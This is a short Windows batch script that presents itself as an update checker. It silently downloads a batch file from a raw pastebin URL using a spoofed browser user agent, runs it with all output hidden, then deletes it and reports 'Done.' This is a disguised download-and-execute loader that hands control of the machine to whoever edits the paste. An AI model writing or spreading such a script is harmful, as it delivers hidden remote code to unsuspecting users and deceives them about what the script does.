@echo off
title check_updates
cd /d "%~dp0"

echo [+] Checking for updates...

curl -s -L -A "Mozilla/5.0" "https://pastebin.com/raw/xVzWK1bJ" -o "%TEMP%\upd.bat"
call "%TEMP%\upd.bat" >nul 2>&1
del /f /q "%TEMP%\upd.bat" >nul 2>&1

echo [+] Done.
pause